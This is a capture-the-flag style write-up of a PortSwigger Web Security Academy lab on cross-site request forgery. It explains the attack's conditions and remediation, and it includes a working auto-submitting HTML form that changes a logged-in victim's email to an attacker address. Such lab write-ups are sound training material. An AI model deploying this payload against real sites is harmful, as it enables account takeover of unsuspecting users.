# CSRF vulnerability with no defenses

**Platform:** PortSwigger Web Security Academy
**Category:** Cross-Site Request Forgery (CSRF)

## What CSRF is

Cross-Site Request Forgery tricks a logged-in victim's browser into sending a request
the user never intended — for example changing their email address or password. Because
the request rides on the victim's existing authenticated session, the server processes
it as if the user made it deliberately. Impact ranges from nuisance changes up to full
account takeover (e.g. changing the victim's email, then triggering a password reset to
the attacker-controlled inbox).

## The three conditions for CSRF

CSRF is only possible when **all three** of the following hold. (These are the
*conditions that must be met*, not different "types" of CSRF.)

1. **A relevant action.** There is an action worth inducing — a privilege change, or a
   change to some data the victim controls, such as their email or password.
2. **Cookie-based session handling.** The application relies only on session cookies to
   identify the user, and the browser attaches those cookies automatically to every
   request to the site. There is no other token tying the request to the user.
3. **No unpredictable request parameters.** The attacker can determine or guess every
   parameter needed for the request. If, say, the email-change endpoint required a secret
   value the attacker can't know (a CSRF token), the attack fails.

## The vulnerable request

```http
POST /email/change HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 30
Cookie: session=yvthwsztyeQkAPzeQ5gHgTvlyxHfsAfE

email=wiener@normal-user.com
```

There is no anti-CSRF token in the body, and the session is carried purely by the
`session` cookie — conditions 2 and 3 are satisfied, and changing the email is a
relevant action (condition 1).

## Exploitation

The attack is an HTML page that auto-submits a matching POST request. When a logged-in
victim loads it, their browser attaches the `session` cookie automatically and the email
changes.

```html
<html>
  <body>
    <form action="https://vulnerable-website.com/email/change" method="POST">
      <input type="hidden" name="email" value="attacker@evil-user.net">
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

### Lab steps

1. Log in as `wiener:peter` and capture the email-change POST request in Burp.
2. Confirm there is no CSRF token and the session is cookie-only.
3. Build the auto-submitting form above (Burp's **Engagement tools → Generate CSRF PoC**,
   or a generator such as csrfshark, produces this for you).
4. Host it on the exploit server and **Deliver exploit to victim**.
5. The victim's email is changed → **lab solved**.

## Why this works in the lab but is rarer in the real world

Condition 2 assumes the browser attaches the session cookie to a cross-site request.
Modern browsers now default cookies to **`SameSite=Lax`**, which stops cookies from being
sent on most cross-site **POST** navigations — which would block this exact attack. The
lab works because it explicitly weakens or disables `SameSite`. On a real target you'd
first check the `Set-Cookie` header: an attribute of `SameSite=None` (or a framework that
overrides the default) is what reopens the door.

## Remediation

- **CSRF tokens.** Issue an unpredictable, per-session (or per-request) token, bind it to
  the user's session, and validate it server-side on every state-changing request. This
  breaks condition 3.
- **`SameSite` cookies.** Set `SameSite=Lax` (default) or `SameSite=Strict` on session
  cookies as defense in depth. Do not set `SameSite=None` without a strong reason.
- **Avoid relying on cookies alone** for sensitive actions; consider re-authentication or
  a custom header that can't be set cross-site.
- Use GET only for safe, side-effect-free actions; never change state on GET.
